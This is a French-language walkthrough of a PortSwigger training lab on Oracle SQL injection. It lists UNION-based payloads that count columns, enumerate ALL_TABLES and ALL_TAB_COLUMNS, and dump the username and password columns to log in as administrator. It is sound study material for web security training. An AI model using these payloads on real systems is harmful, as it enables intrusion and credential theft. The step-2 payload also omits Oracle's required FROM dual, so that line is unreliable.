---
icon: database
---

# Énumération de la base de données (Oracle)

### SQL injection attack, listing the database contents on Oracle

{% embed url="https://portswigger.net/web-security/sql-injection/examining-the-database/lab-listing-database-contents-oracle" %}

* **Contexte / vulnérabilité :** filtre `category` vulnérable à l’injection SQL (résultats renvoyés dans la réponse). Utiliser `ORDER BY` / `UNION` permet d’énumérer et d’extraire des données depuis les vues système Oracle.
* **Objectif :** identifier la table d’utilisateurs, lister ses colonnes, extraire les paires `username` / `password` et se connecter en tant qu’`administrator`.

### Étapes concises (payloads fournis)

1.  **Déterminer le nombre de colonnes**\
    Tester `ORDER BY` incrémental jusqu’à erreur :

    ```sql
    ' ORDER BY 2-- -
    ' ORDER BY 3-- -
    ```
2. Valider UNION SELECT (même nombre de colonnes que la requête originale) :

```sql
' UNION SELECT '1','2'-- -
```

3. **Lister les tables (Oracle)** — utiliser `ALL_TABLES` :

```sql
' UNION SELECT NULL, table_name FROM all_tables-- -
```

(Adapter `NULL`/nombre de colonnes selon la requête vulnérable.)

4. Lister les colonnes d’une table identifiée (ici USERS\_JREIFY) :

```sql
' UNION SELECT NULL, column_name
  FROM all_tab_columns
  WHERE table_name = 'USERS_JREIFY'-- -
```

_Remarque :_ Oracle normalise les noms non-quotés en MAJUSCULES.

5. Extraire le contenu (dump) — exemple avec colonnes identifiées :

```sql
' UNION SELECT USERNAME_SWTJLF, PASSWORD_NTBPBA
  FROM USERS_JREIFY-- -
```

Ajuster l’ordre/types; utiliser `TO_CHAR`, `CAST` ou `NULL` pour faire correspondre les types si nécessaire.

6. **Connexion admin**

* Utiliser les identifiants exfiltrés sur la page de login.
* Ou, si nécessaire, exécuter un bypass d’authentification une fois les colonnes confirmées.

Précisions techniques utiles

* Si UNION échoue pour cause de types différents, remplacer les colonnes par NULL ou TO\_CHAR(col) pour forcer la compatibilité.
* Les vues exposant métadonnées (ALL\_TABLES, ALL\_TAB\_COLUMNS, DBA\_\*) peuvent être restreintes par les privilèges du compte DB ; l’accès varie selon les droits applicatifs.
* Oracle requiert souvent des noms en MAJUSCULES pour la comparaison table\_name = 'USERS\_JREIFY' sauf si la table a été créée entre guillemets.

Impact

* Compromission d’identifiants, élévation d’accès, exfiltration/modification de données, contrôle applicatif complet.
